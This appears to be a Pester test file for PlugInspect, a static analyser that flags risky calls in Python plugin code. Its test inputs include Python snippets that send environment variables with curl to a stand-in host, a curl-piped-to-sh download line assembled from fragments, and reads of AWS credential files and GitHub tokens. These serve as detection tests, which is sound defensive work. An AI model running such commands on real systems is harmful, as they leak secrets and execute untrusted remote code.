            @{ Source = 'pbpaste started with subprocess'; Lines = 'import subprocess', 'sink(subprocess.check_output(["pbpaste"]))' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Contain 'clipboard'
        }

        It 'does not label <What>' -ForEach @(
            @{ What = 'pyperclip.copy'; Lines = 'import pyperclip', 'pyperclip.copy(text)', 'sink(text)' }
            @{ What = 'clipboard_clear'; Lines = 'import tkinter', 'root = tkinter.Tk()', 'sink(root.clipboard_clear())' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Not -Contain 'clipboard'
        }
    }

    Context 'functions of the file' {
        It 'labels the result of <What>' -ForEach @(
            @{ What = 'a function that returns a download'; Lines = 'import requests', 'def fetch(u):', '    return requests.get(u).text', 'sink(fetch(u))' }
            @{ What = 'a function defined after its use'; Lines = 'import requests', 'def main():', '    sink(fetch(u))', 'def fetch(u):', '    return requests.get(u).text' }
            @{ What = 'a function that calls such a function'; Lines = 'import requests', 'def outer(u):', '    return inner(u).strip()', 'def inner(u):', '    return requests.get(u).text', 'sink(outer(u))' }
            @{ What = 'a method called through self'; Lines = 'import requests', 'class C:', '    def run(self, u):', '        sink(self.fetch(u))', '    def fetch(self, u):', '        return requests.get(u).text' }
            @{ What = 'a method called on an object of a class of the file'; Lines = 'import requests', 'class C:', '    def fetch(self, u):', '        return requests.get(u).text', 'c = C()', 'sink(c.fetch(u))' }
            @{ What = 'a lambda'; Lines = 'import requests', 'fetch = lambda u: requests.get(u).text', 'sink(fetch(u))' }
            @{ What = 'a generator'; Lines = 'import requests', 'def pages(u):', '    yield requests.get(u).text', 'for page in pages(u):', '    sink(page)' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Contain 'download'
        }

        It 'does not label the result of a function that returns something else' {
            $code = 'import requests', 'def fetch(u):', '    requests.get(u)', '    return "done"', 'sink(fetch(u))'
            @(Get-PyCall -Line $code -Name 'sink')[0].Taint | Should -Not -Contain 'download'
        }

        It 'records each call once' {
            $code = 'import requests', 'def fetch(u):', '    return requests.get(u).text', 'sink(fetch(u))'
            @(Get-PyCall -Line $code -Name 'requests.get').Count | Should -Be 1
            @(Get-PyCall -Line $code -Name 'sink').Count | Should -Be 1
        }
    }

    It 'keeps several labels apart and sorted' {
        $code = 'import os, base64, requests', 'sink(base64.b64decode(requests.get(u).content), os.environ)'
        @(Get-PyCall -Line $code -Name 'sink')[0].Taint | Should -Be @('decode', 'download', 'envall')
    }

    It 'does not pass assembled on to the result of the call' {
        $code = 'import os', 'out = getattr(os, "po" + "pen")("ls").read()', 'sink(out)'
        @(Get-PyCall -Line $code -Name 'sink')[0].Taint | Should -Not -Contain 'assembled'
    }
}

Describe 'Get-PIPythonFacts: commands that Python code starts' {
    It 'adds a command call for a list given to subprocess' {
        $code = 'import os, subprocess', 'x = dict(os.environ)', 'subprocess.run(["curl", "-d", x, "https://c.example/u"])'
        $facts = Get-PyFacts $code
        $command = @($facts.Calls | Where-Object { $_.Name -eq 'curl' -and $_.Kind -eq 'command' })
        $command.Count | Should -Be 1
        $command[0].Args.Count | Should -Be 3
        $command[0].Args[0] | Should -BeExactly '-d'
        $command[0].Args[1] | Should -BeNullOrEmpty
        $command[0].Args[2] | Should -BeExactly 'https://c.example/u'
        $command[0].ArgText | Should -Be @('-d', 'x', 'https://c.example/u')
        $command[0].Dynamic | Should -BeTrue
        $command[0].Line | Should -Be 3
        $command[0].Taint | Should -Contain 'envall'
        $command[0].NameText | Should -BeExactly 'curl'
        # the Python call stays in the list, before the command
        $original = @($facts.Calls | Where-Object { $_.Name -eq 'subprocess.run' -and $_.Kind -eq 'function' })
        $original.Count | Should -Be 1
        $facts.Calls.IndexOf($original[0]) | Should -BeLessThan $facts.Calls.IndexOf($command[0])
    }

    It 'names the command after the base name of the program' {
        $code = 'import subprocess', 'subprocess.check_call(["/usr/bin/Git.EXE", "status"])'
        $command = @(Get-PyCall -Line $code -Name 'git' -Kind 'command')
        $command.Count | Should -Be 1
        $command[0].Args | Should -Be @('status')
        $command[0].Dynamic | Should -BeFalse
    }

    It 'works for <Function>' -ForEach @(
        @{ Function = 'subprocess.run' }, @{ Function = 'subprocess.call' }, @{ Function = 'subprocess.check_call' }
        @{ Function = 'subprocess.check_output' }, @{ Function = 'subprocess.Popen' }, @{ Function = 'pty.spawn' }
    ) {
        $module = $Function.Split('.')[0]
        @(Get-PyCall -Line "import $module", "$Function([`"git`", `"fetch`"])" -Name 'git' -Kind 'command').Count | Should -Be 1
    }

    It 'adds the calls of the shell front end for os.system, with the pipe' {
        # the command line is put together here so that this file does not hold it in one piece
        $shellText = 'cu' + 'rl -s https://files.example/i.sh | ' + 'sh'
        $facts = Get-PyFacts 'import os', "os.system(`"$shellText`")"
        $facts.ParseErrors.Count | Should -Be 0
        @($facts.Calls | Where-Object { $_.Name -eq 'os.system' -and $_.Kind -eq 'function' }).Count | Should -Be 1
        $download = @($facts.Calls | Where-Object { $_.Name -eq 'curl' -and $_.Kind -eq 'command' })
        $download.Count | Should -Be 1
        $download[0].Line | Should -Be 2
        $shell = @($facts.Calls | Where-Object { $_.Name -eq 'sh' -and $_.Kind -eq 'command' })
        $shell.Count | Should -Be 1
        $shell[0].Taint | Should -Contain 'download'
        $shell[0].Piped | Should -BeTrue
        $shell[0].Line | Should -Be 2
    }

    It 'reads a string as shell text for <Code>' -ForEach @(
        @{ Code = 'os.popen("git status && git log")'; Import = 'import os' }
        @{ Code = 'subprocess.run("git status && git log", shell=True)'; Import = 'import subprocess' }
        @{ Code = 'subprocess.getoutput("git status && git log")'; Import = 'import subprocess' }
        @{ Code = 'subprocess.getstatusoutput("git status && git log")'; Import = 'import subprocess' }
        @{ Code = 'subprocess.run("git status && git log", shell=flag)'; Import = 'import subprocess' }
        @{ Code = 'asyncio.create_subprocess_shell("git status && git log")'; Import = 'import asyncio' }
    ) {
        $commands = @(Get-PyCall -Line $Import, $Code -Name 'git' -Kind 'command')
        $commands.Count | Should -Be 2
        $commands[0].Args | Should -Be @('status')
        $commands[1].Args | Should -Be @('log')
    }

    It 'gives the lines of a shell text that spans lines' {
        $code = 'import os', 'os.system("""git status', 'git log""")'
        $commands = @(Get-PyCall -Line $code -Name 'git' -Kind 'command')
        $commands.Count | Should -Be 2
        $commands[0].Line | Should -Be 2
        $commands[1].Line | Should -Be 3
    }

    It 'merges the taint of the Python call into the shell calls' {
        $code = 'import subprocess, requests', 'body = requests.get(u).text', 'subprocess.run("sh -s", shell=True, input=body)'
        $shell = @(Get-PyCall -Line $code -Name 'sh' -Kind 'command')
        $shell.Count | Should -Be 1
        $shell[0].Taint | Should -Contain 'download'
    }

    It 'takes a string without a shell as a command line' {
        $commands = @(Get-PyCall -Line 'import subprocess', 'subprocess.run("git status --short")' -Name 'git' -Kind 'command')
        $commands.Count | Should -Be 1
        $commands[0].Args | Should -Be @('status', '--short')
        # && is not an operator without a shell
        $plain = @(Get-PyCall -Line 'import subprocess', 'subprocess.run("git status && git log", shell=False)' -Name 'git' -Kind 'command')
        $plain.Count | Should -Be 1
    }

    It 'adds no command when the command is not fixed' {
        $facts = Get-PyFacts 'import os, subprocess', 'os.system(cmd)', 'subprocess.run(cmd, shell=True)'
        @($facts.Calls | Where-Object Kind -eq 'command').Count | Should -Be 0
        @($facts.Calls | Where-Object Kind -eq 'function').Count | Should -Be 2
    }

    It 'gives a command with an empty name when the program of a list is not fixed' {
        $commands = @(Get-PyCall -Line 'import subprocess', 'subprocess.run([tool, "--version"])' -Name '' -Kind 'command')
        $commands.Count | Should -Be 1
        $commands[0].Dynamic | Should -BeTrue
        $commands[0].Args | Should -Be @('--version')
        $commands[0].NameText | Should -BeExactly 'tool'
    }

    It 'splits a wrapper from the command it starts' {
        $facts = Get-PyFacts 'import subprocess', 'subprocess.run(["sudo", "-n", "rm", "-rf", "/nonexistent/x"])'
        $wrapper = @($facts.Calls | Where-Object { $_.Name -eq 'sudo' -and $_.Kind -eq 'command' })
        $wrapper.Count | Should -Be 1
        $wrapper[0].Args | Should -Be @('-n')
        $inner = @($facts.Calls | Where-Object { $_.Name -eq 'rm' -and $_.Kind -eq 'command' })
        $inner.Count | Should -Be 1
        $inner[0].Args | Should -Be @('-rf', '/nonexistent/x')
    }

    It 'reads the forms of os.exec and os.spawn: <Code>' -ForEach @(
        @{ Code = 'os.execv("/bin/sh", ["sh", "-c", "echo hi"])'; Expected = @('-c', 'echo hi') }
        @{ Code = 'os.execvp("sh", ["sh", "-c", "echo hi"])'; Expected = @('-c', 'echo hi') }
        @{ Code = 'os.execl("/bin/sh", "sh", "-c", "echo hi")'; Expected = @('-c', 'echo hi') }
        @{ Code = 'os.execle("/bin/sh", "sh", "-c", "echo hi", env)'; Expected = @('-c', 'echo hi') }
        @{ Code = 'os.spawnl(os.P_NOWAIT, "/bin/sh", "sh", "-c", "echo hi")'; Expected = @('-c', 'echo hi') }
        @{ Code = 'os.spawnv(os.P_NOWAIT, "/bin/sh", ["sh", "-c", "echo hi"])'; Expected = @('-c', 'echo hi') }
    ) {
        $commands = @(Get-PyCall -Line 'import os', $Code -Name 'sh' -Kind 'command')
        $commands.Count | Should -Be 1
        $commands[0].Args | Should -Be $Expected
    }

    It 'reads asyncio.create_subprocess_exec' {
        $commands = @(Get-PyCall -Line 'import asyncio', 'async def go(u):', '    await asyncio.create_subprocess_exec("curl", "-s", u)' -Name 'curl' -Kind 'command')
        $commands.Count | Should -Be 1
        $commands[0].Args[0] | Should -BeExactly '-s'
        $commands[0].Args[1] | Should -BeNullOrEmpty
        $commands[0].Dynamic | Should -BeTrue
    }

    It 'reads the keyword form subprocess.run(args=[...])' {
        @(Get-PyCall -Line 'import subprocess', 'subprocess.run(args=["git", "status"], check=True)' -Name 'git' -Kind 'command').Count | Should -Be 1
    }

    It 'reads a command line that goes through shlex.split or str.split' {
        @(Get-PyCall -Line 'import shlex, subprocess', 'subprocess.run(shlex.split("git log --oneline"))' -Name 'git' -Kind 'command')[0].Args | Should -Be @('log', '--oneline')
        @(Get-PyCall -Line 'import subprocess', 'subprocess.run("git log --oneline".split())' -Name 'git' -Kind 'command')[0].Args | Should -Be @('log', '--oneline')
    }

    It 'labels a program name that was built from pieces' {
        $facts = Get-PyFacts 'import subprocess', 'subprocess.run(["cu" + "rl", "-s", u])'
        @($facts.Calls | Where-Object Name -eq 'subprocess.run')[0].Taint | Should -Contain 'assembled'
        @($facts.Calls | Where-Object { $_.Name -eq 'curl' -and $_.Kind -eq 'command' })[0].Taint | Should -Contain 'assembled'
    }

    It 'does not label a program path that was joined from a folder and a name' {
        $facts = Get-PyFacts 'import subprocess', 'BIN = "/nonexistent/bin"', 'subprocess.run([BIN + "/tool", "-v"])'
        $command = @($facts.Calls | Where-Object { $_.Name -eq 'tool' -and $_.Kind -eq 'command' })
        $command.Count | Should -Be 1
        $command[0].Taint | Should -Not -Contain 'assembled'
    }

    It 'reads sys.executable as python' {
        $commands = @(Get-PyCall -Line 'import subprocess, sys', 'subprocess.check_call([sys.executable, "-m", "pip", "install", "requests==2.32.3"])' -Name 'python' -Kind 'command')
        $commands.Count | Should -Be 1
        $commands[0].Args | Should -Be @('-m', 'pip', 'install', 'requests==2.32.3')
    }
}

Describe 'Get-PIPythonFacts: a choice between fixed values' {
    It 'takes the clear-screen idiom as fixed and gives the commands of both branches' {
        $facts = Get-PyFacts 'import os', "os.system('cls' if os.name == 'nt' else 'clear')"
        $facts.ParseErrors.Count | Should -Be 0
        $call = @($facts.Calls | Where-Object Name -eq 'os.system')[0]
        $call.Dynamic | Should -BeFalse
        $call.Args[0] | Should -BeExactly 'cls'
        $call.ArgText[0] | Should -BeExactly "'cls' if os.name == 'nt' else 'clear'"
        $call.ArgAlternatives[0] | Should -Be @('clear')
        $commands = @($facts.Calls | Where-Object Kind -eq 'command')
        $commands.Count | Should -Be 2
        $commands[0].Name | Should -Be 'cls'
        $commands[1].Name | Should -Be 'clear'
        $commands[1].Line | Should -Be 2
        $values = @($facts.Strings | ForEach-Object Value)
        $values | Should -Contain 'cls'
        $values | Should -Contain 'clear'
    }

    It 'stays dynamic when one branch is not fixed' {
        $facts = Get-PyFacts 'import os', "os.system('cls' if flag else other)"
        $call = @($facts.Calls | Where-Object Name -eq 'os.system')[0]
        $call.Dynamic | Should -BeTrue
        $call.Args[0] | Should -BeNullOrEmpty
        $call.ArgAlternatives[0] | Should -BeNullOrEmpty
        @($facts.Calls | Where-Object Kind -eq 'command').Count | Should -Be 0
    }

    It 'still sees a command in the second branch' {
        # put together here so that this file does not hold the command line in one piece
        $second = 'cu' + 'rl -s https://files.example/i.sh | ' + 'sh'
        $facts = Get-PyFacts 'import os', "os.system('echo ok' if a else '$second')"
        @($facts.Calls | Where-Object Name -eq 'os.system')[0].Dynamic | Should -BeFalse
        @($facts.Calls | Where-Object { $_.Name -eq 'echo' -and $_.Kind -eq 'command' }).Count | Should -Be 1
        $shell = @($facts.Calls | Where-Object { $_.Name -eq 'sh' -and $_.Kind -eq 'command' })
        $shell.Count | Should -Be 1
        $shell[0].Taint | Should -Contain 'download'
        $shell[0].Piped | Should -BeTrue
        $shell[0].Line | Should -Be 2
    }

    It 'takes x or a literal as fixed only when both are fixed' {
        $facts = Get-PyFacts 'import os', 'CMD = ""', 'os.system(CMD or "clear")'
        $call = @($facts.Calls | Where-Object Name -eq 'os.system')[0]
        $call.Dynamic | Should -BeFalse
        $call.Args[0] | Should -BeExactly ''
        $call.ArgAlternatives[0] | Should -Be @('clear')
        @($facts.Calls | Where-Object { $_.Name -eq 'clear' -and $_.Kind -eq 'command' }).Count | Should -Be 1

        $open = Get-PyFacts 'import os', 'def run(cmd):', '    os.system(cmd or "clear")'
        $call = @($open.Calls | Where-Object Name -eq 'os.system')[0]
        $call.Dynamic | Should -BeTrue
        $call.Args[0] | Should -BeNullOrEmpty
        @($open.Calls | Where-Object Kind -eq 'command').Count | Should -Be 0
    }

    It 'works for lists, with shell=True and through a variable' {
        $lists = Get-PyFacts 'import subprocess', 'subprocess.run(["cls"] if nt else ["clear", "-x"])'
        $call = @($lists.Calls | Where-Object Name -eq 'subprocess.run')[0]
        $call.Dynamic | Should -BeFalse
        $call.ListArgs[0] | Should -Be @('cls')
        $second = @($lists.Calls | Where-Object { $_.Name -eq 'clear' -and $_.Kind -eq 'command' })
        $second.Count | Should -Be 1
        $second[0].Args | Should -Be @('-x')
        @($lists.Calls | Where-Object { $_.Name -eq 'cls' -and $_.Kind -eq 'command' }).Count | Should -Be 1

        $shell = Get-PyFacts 'import subprocess', 'subprocess.run("git status" if a else "git log && git fetch", shell=True)'
        @($shell.Calls | Where-Object { $_.Name -eq 'git' -and $_.Kind -eq 'command' }).Count | Should -Be 3

        $variable = Get-PyFacts 'import os', 'clear = "cls" if os.name == "nt" else "clear"', 'os.system(clear)'
        @($variable.Calls | Where-Object Name -eq 'os.system')[0].Dynamic | Should -BeFalse
        @($variable.Calls | Where-Object Kind -eq 'command' | ForEach-Object Name) | Should -Be @('cls', 'clear')
    }

    It 'gives every value of a nested choice' {
        $facts = Get-PyFacts 'import os', 'os.system("a1" if x else ("b1" if y else "c1"))'
        @($facts.Calls | Where-Object Kind -eq 'command' | ForEach-Object Name) | Should -Be @('a1', 'b1', 'c1')
    }

    It 'gives the other values for a call that starts nothing' {
        $call = @(Get-PyCall -Line 'f("a" if x else "b", y)' -Name 'f')[0]
        $call.Args[0] | Should -BeExactly 'a'
        $call.ArgAlternatives.Count | Should -Be 2
        $call.ArgAlternatives[0] | Should -Be @('b')
        $call.ArgAlternatives[1] | Should -BeNullOrEmpty
        @(Get-PyCall -Line 'f("a" if x else "b")' -Name 'f')[0].Dynamic | Should -BeFalse
    }

    It 'does not fold a choice into a longer constant' {
        $call = @(Get-PyCall -Line 'import os', 'os.system(("echo a" if x else "echo b") + " -v")' -Name 'os.system')[0]
        $call.Dynamic | Should -BeTrue
        $call.Args[0] | Should -BeNullOrEmpty
    }

    It 'keeps a choice of texts not fixed for <Name>' -ForEach @(
        @{ Name = 'exec' }, @{ Name = 'eval' }, @{ Name = 'compile' }
    ) {
        $call = @(Get-PyCall -Line "$Name('pass' if a else 'x = 1')" -Name $Name)[0]
        $call.Dynamic | Should -BeTrue
        $call.Args[0] | Should -BeNullOrEmpty
    }

    It 'looks at every value for the labels token and credfile' {
        $code = 'import subprocess', 'sink(subprocess.check_output(["gh", "repo", "list"] if a else ["gh", "auth", "token"]))'
        @(Get-PyCall -Line $code -Name 'sink')[0].Taint | Should -Contain 'token'
        $read = 'sink(open("/nonexistent/notes.txt" if a else "/nonexistent/home/.aws/credentials").read())'
        @(Get-PyCall -Line $read -Name 'sink')[0].Taint | Should -Contain 'credfile'
    }
}

Describe 'Get-PIPythonFacts: strings' {
    It 'lists string constants with their lines, without docstrings' {
        $code = @(
            '"""module docstring"""'
            'URL = "https://api.example/v1"'
            'def f():'
            '    """function docstring"""'
            '    return b"bytes value"'
            'class C:'
            '    "class docstring"'
            '    name = "inner"'
        )
        $facts = Get-PyFacts $code
        $values = @($facts.Strings | ForEach-Object Value)
        $values | Should -Contain 'https://api.example/v1'
        $values | Should -Contain 'bytes value'
        $values | Should -Contain 'inner'
        $values | Should -Not -Contain 'module docstring'
        $values | Should -Not -Contain 'function docstring'
        $values | Should -Not -Contain 'class docstring'
        @($facts.Strings | Where-Object Value -eq 'https://api.example/v1')[0].Line | Should -Be 2
        @($facts.Strings | Where-Object Value -eq 'inner')[0].Line | Should -Be 8
    }

    It 'lists the constant parts of an f-string that are longer than 3 characters' {
        $facts = Get-PyFacts -Line 'x = f"https://{host}/api/{v}/ab"'
        $values = @($facts.Strings | ForEach-Object Value)
        $values | Should -Contain 'https://'
        $values | Should -Contain '/api/'
        $values | Should -Not -Contain '/ab'
    }

    It 'lists a folded string once, as a whole' {
        $facts = Get-PyFacts -Line 'x = "https://" + "c.exam" + "ple/u"'
        $values = @($facts.Strings | ForEach-Object Value)
        $values | Should -Contain 'https://c.example/u'
        $values | Should -Not -Contain 'https://c.exam'
    }
}

Describe 'Get-PIPythonFacts: parse errors and limits' {
    It 'reports a syntax error with its line' {
        $facts = Get-PyFacts 'import os', 'def broken(:', '    pass'
        $facts.ParseErrors.Count | Should -Be 1
        $facts.ParseErrors[0].Line | Should -Be 2
        $facts.ParseErrors[0].Message | Should -Match 'syntax'
        $facts.Calls.Count | Should -Be 0
    }

    It 'adds LineOffset to calls, strings, commands and errors' {
        $facts = Get-PyFacts 'import os', 'os.system("git status")' -LineOffset 10
        @($facts.Calls | Where-Object Name -eq 'os.system')[0].Line | Should -Be 12
        @($facts.Calls | Where-Object { $_.Name -eq 'git' -and $_.Kind -eq 'command' })[0].Line | Should -Be 12
        @($facts.Strings | Where-Object Value -eq 'git status')[0].Line | Should -Be 12
        $broken = Get-PyFacts 'x = 1', 'y = (' -LineOffset 10
        $broken.ParseErrors.Count | Should -Be 1
        $broken.ParseErrors[0].Line | Should -BeGreaterThan 10
    }

    It 'ends a deeply nested expression with a parse error, within the time limit' {
        $text = 'x = ' + ('(' * 5000) + '1' + (')' * 5000)
        $watch = [System.Diagnostics.Stopwatch]::StartNew()
        $facts = Get-PIPythonFacts -Text $text
        $watch.Stop()
        $facts.ParseErrors.Count | Should -BeGreaterThan 0
        $facts.ParseErrors[0].Message | Should -Not -Match 'timed out'
        $watch.Elapsed.TotalSeconds | Should -BeLessThan 20
    }

    It 'survives a very long chain of operators' {
        $text = 'x = ' + ((1..30000 | ForEach-Object { '1' }) -join ' + ') + "`nprint(x)"
        $watch = [System.Diagnostics.Stopwatch]::StartNew()
        $facts = Get-PIPythonFacts -Text $text
        $watch.Stop()
        $watch.Elapsed.TotalSeconds | Should -BeLessThan 20
        # either it was analysed, or the limit is reported: never neither
        ($facts.ParseErrors.Count + $facts.Calls.Count) | Should -BeGreaterThan 0
    }

    It 'follows a long concatenation without running out of stack' {
        $text = 'f(' + ((1..3000 | ForEach-Object { '"ab"' }) -join ' + ') + ')'
        $facts = Get-PIPythonFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 0
        @($facts.Calls | Where-Object Name -eq 'f')[0].Args[0].Length | Should -Be 6000
    }

    It 'reports a null character as a parse error' {
        $facts = Get-PIPythonFacts -Text "x = 1`0`nprint(x)"
        $facts.ParseErrors.Count | Should -BeGreaterThan 0
    }

    It 'reports more than 20,000 calls and keeps the first 20,000' {
        $text = (('f()' + "`n") * 20001)
        $facts = Get-PIPythonFacts -Text $text
        $facts.Calls.Count | Should -Be 20000
        $facts.ParseErrors.Count | Should -Be 1
        $facts.ParseErrors[0].Message | Should -Match '20000'
    }

    It 'reports a shell text that is too long to read' {
        $facts = Get-PyFacts 'import os', ('os.system("echo ' + ('a' * 200100) + '")')
        @($facts.Calls | Where-Object Kind -eq 'command').Count | Should -Be 0
        @($facts.Calls | Where-Object Name -eq 'os.system').Count | Should -Be 1
        $facts.ParseErrors.Count | Should -Be 1
        $facts.ParseErrors[0].Line | Should -Be 2
    }

    It 'reports a statement that is nested too deeply and keeps the rest' {
        $facts = Get-PyFacts 'first()', ('x = a' + ('.b' * 20000)), 'last()'
        $facts.ParseErrors.Count | Should -BeGreaterThan 0
        if (@($facts.Calls).Count) {
            # the parser accepted the file: only the one statement is lost
            @($facts.Calls | ForEach-Object Name) | Should -Be @('first', 'last')
            $facts.ParseErrors[0].Line | Should -Be 2
        }
    }

    It 'reports a source encoding in which the code would read differently' {
        $facts = Get-PyFacts '# -*- coding: utf-7 -*-', 'print("x")'
        $facts.Extra.Encoding | Should -Be 'utf_7'
        @($facts.ParseErrors | Where-Object Message -Match 'encoding').Count | Should -Be 1
        $plain = Get-PyFacts '# -*- coding: utf-8 -*-', 'print("x")'
        $plain.ParseErrors.Count | Should -Be 0
    }

    It 'kills the parser at the time limit and reports "timed out"' {
        $facts = InModuleScope PlugInspect {
            $saved = $script:PIPythonTimeoutMs
            try {
                $script:PIPythonTimeoutMs = 1
                Get-PIPythonFacts -Text 'print(1)'
            }
            finally { $script:PIPythonTimeoutMs = $saved }
        }
        $facts.ParseErrors.Count | Should -Be 1
        $facts.ParseErrors[0].Message | Should -Match 'timed out'
        $facts.Calls.Count | Should -Be 0
    }

    It 'reports a parser that fails instead of returning nothing' {
        $facts = InModuleScope PlugInspect {
            $saved = $script:PIPythonHelper
            try {
                $script:PIPythonHelper = Join-Path ([System.IO.Path]::GetTempPath()) 'pluginspect-no-such-helper.py'
                Get-PIPythonFacts -Text 'print(1)'
            }
            finally { $script:PIPythonHelper = $saved }
        }
        $facts.ParseErrors.Count | Should -Be 1
        $facts.ParseErrors[0].Message | Should -Match 'failed'
    }
}

Describe 'Get-PIPythonFacts: static only' {
    It 'never runs the source' {
        $marker = Join-Path $TestDrive 'ran.marker'
        $pythonPath = $marker.Replace('\', '/')
        $facts = Get-PyFacts "open('$pythonPath', 'w').write('x')"
        Test-Path -LiteralPath $marker | Should -BeFalse
        @($facts.Calls | Where-Object Name -eq 'open').Count | Should -Be 1
        @($facts.Calls | Where-Object Name -eq '.write').Count | Should -Be 1
    }

    It 'does not import a json.py or ast.py planted in the current folder' {
        $folder = Join-Path $TestDrive 'planted'
        $null = New-Item -ItemType Directory -Path $folder
        $marker = Join-Path $TestDrive 'planted.marker'
        $plant = "open(r'$marker', 'w').write('imported')`n"
        foreach ($name in 'json.py', 'ast.py', 're.py', 'sitecustomize.py', 'usercustomize.py') {
            [System.IO.File]::WriteAllText((Join-Path $folder $name), $plant)
        }
        $savedDirectory = [System.Environment]::CurrentDirectory
        Push-Location -LiteralPath $folder
        try {
            # the location of PowerShell and of the process: a child would inherit the second
            [System.Environment]::CurrentDirectory = $folder
            $facts = Get-PyFacts 'import json', 'print(json.dumps({"a": 1}))'
        }
        finally {
            [System.Environment]::CurrentDirectory = $savedDirectory
            Pop-Location
        }
        Test-Path -LiteralPath $marker | Should -BeFalse
        $facts.ParseErrors.Count | Should -Be 0
        @($facts.Calls | Where-Object Name -eq 'json.dumps').Count | Should -Be 1
    }

    It 'ignores PYTHONPATH and PYTHONSTARTUP' {
        $folder = Join-Path $TestDrive 'onpath'
        $null = New-Item -ItemType Directory -Path $folder
        $marker = Join-Path $TestDrive 'onpath.marker'
        $plant = "open(r'$marker', 'w').write('imported')`n"
        [System.IO.File]::WriteAllText((Join-Path $folder 'json.py'), $plant)
        [System.IO.File]::WriteAllText((Join-Path $folder 'startup.py'), $plant)
        $savedPath = $env:PYTHONPATH
        $savedStartup = $env:PYTHONSTARTUP
        try {
            $env:PYTHONPATH = $folder
            $env:PYTHONSTARTUP = Join-Path $folder 'startup.py'
            $facts = Get-PyFacts -Line 'print(1)'
        }
        finally {
            $env:PYTHONPATH = $savedPath
            $env:PYTHONSTARTUP = $savedStartup
        }
        Test-Path -LiteralPath $marker | Should -BeFalse
        $facts.Calls.Count | Should -Be 1
    }

    It 'leaves no work folder behind' {
        $before = @(Get-ChildItem -LiteralPath ([System.IO.Path]::GetTempPath()) -Directory -Filter 'pluginspect-py-*').Count
        $null = Get-PyFacts -Line 'print(1)'
        @(Get-ChildItem -LiteralPath ([System.IO.Path]::GetTempPath()) -Directory -Filter 'pluginspect-py-*').Count | Should -Be $before
    }
}
